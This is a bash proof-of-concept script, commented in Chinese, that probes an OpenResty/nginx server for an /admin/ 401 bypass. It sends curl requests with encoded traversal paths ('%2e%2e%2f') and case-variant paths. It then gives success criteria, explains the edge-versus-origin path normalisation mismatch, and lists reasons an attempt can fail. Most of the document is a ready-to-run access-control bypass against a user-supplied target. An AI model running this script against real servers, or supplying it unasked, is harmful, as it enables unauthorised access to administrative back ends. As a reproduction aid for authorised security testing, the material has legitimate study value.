#!/usr/bin/env bash
# openresty /admin/ 401 路径归一化绕过 —— 复现与判据
# 用法: bash openresty_admin_401_bypass.sh https://<TARGET>
# 关键: 必须 --path-as-is + --noproxy '*'

set -u
T=${1:?usage: $0 https://<TARGET>}
T=${T%/}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS --path-as-is --noproxy '*' -m 20 -A "$UA")
RAND="zzz-$RANDOM"

probe() { # label path
  local label=$1 path=$2 body; body=$(mktemp)
  local code; code=$("${C[@]}" -o "$body" -D hdr.tmp -w '%{http_code}' "$T$path")
  printf '%-14s %-32s %s %6sB md5=%s\n' "$label" "$path" "$code" "$(stat -c %s "$body")" "$(md5sum "$body" | cut -d' ' -f1)"
  grep -iE '^(server|content-type|www-authenticate|x-powered-by):' hdr.tmp | tr -d '\r' | sed 's/^/               /'
  head -c 220 "$body" | tr -d '\n' | sed 's/^/               BODY: /'; echo
  rm -f "$body"; rm -f hdr.tmp
}

echo "== 1. 基线：原始 /admin/ 应被边缘 401 拦住"
probe baseline     "/admin/"

echo "== 2. 归一化绕过：%2e%2e%2f 让判定路径离开 /admin，但 location /admin/ 仍按原始前缀命中并做 SPA fallback"
probe bypass       "/admin/%2e%2e%2f$RAND"

echo "== 3. 大小写变体：nginx location 区分大小写 → 也越过边缘 401（常被应用层 Host 白名单拦成 403 JSON）"
probe case_upper1  "/Admin/"
probe case_upper2  "/ADMIN/"
probe case_login   "/Admin/login"

echo "== 4. 反向对照：归一化「回到」/admin 仍应 401，证明不是万能放行"
probe ctrl_back    "/admin/../admin/"
probe ctrl_api     "/api/v1/%2e%2e/admin/"

echo "== 5. 继续取后台静态资源：一般仍受应用层受保护后台域名守卫（403 JSON 即到此为止）"
# 从第 2 步 200 正文里 grep 出真实资源基址（本例 /ops-console/assets/index-*.js），再取一次
# probe asset "/ops-console/assets/index-XXXXXXXX.js"

cat <<'EOF'

判据汇总
  1) baseline == 401 且 body 为 openresty/nginx 401 页（无 WWW-Authenticate 也可成立）
  2) bypass  == 200 + HTML，title/注释指向管理后台，资源基址与主站不同，两次 md5 稳定
  3) case_*  == 403 JSON（应用层守卫）→ 边缘 401 已越过，但后台会话/资源未取得；不要升级结论
  4) ctrl_back == 401、ctrl_api == 404/403 → 绕过仅对「离开 /admin 前缀」的形态生效

原理
  边缘 401 判定基于归一化后路径（.. 被消解 → 不再属于 /admin）
  origin  location /admin/ 基于原始字面前缀（仍命中 → SPA fallback 返回后台 index.html）

失败常见原因
  - 漏 --path-as-is：客户端把 %2e%2e%2f 提前归一化 → 只剩 /admin/xxx 或 /zzz
  - 走了本地 HTTP 代理（路径/Host 改写）
  - 用浏览器直接访问：浏览器会归一化，必须 curl / 裸 socket
  - 边缘自身在回源前就完成解码+归一化 → 401 仍回
EOF